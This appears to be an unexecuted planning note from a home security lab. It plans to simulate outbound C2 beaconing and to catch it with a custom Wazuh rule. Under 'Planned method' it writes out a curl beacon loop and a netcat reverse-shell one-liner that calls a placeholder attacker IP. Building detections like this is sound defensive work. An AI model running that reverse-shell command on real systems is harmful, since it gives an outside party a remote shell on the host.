# Simulation 05 — Outbound Beaconing / C2

**Status:** ⬜ not executed (lab pending rebuild)

## Planned method

Simulated beacon from the victim host — a periodic outbound loop:

```bash
# beacon loop: request to same external-ish destination every N seconds
while true; do curl -s http://<destination>/ > /dev/null; sleep 10; done
```

or a reverse shell (`nc -e /bin/sh <attacker-ip> <port>`) for a stronger story.

## Expected signal

- Periodic outbound connections from a single host to the same destination
- The most "SOC-like" detection of the set — this is what real alerting is for
- Target for custom rule `100003` (outbound beaconing, level 8)

## Evidence (pending)

- [ ] Connection logs showing the periodic pattern
- [ ] Wazuh alert with timestamp
- [ ] Paired screenshot: beacon loop running + Wazuh alert, same timestamp

## Findings / tuning notes (pending)

*(what alerted → interval sensitivity → residual risk: jitter/beaconing below threshold, encrypted C2)*
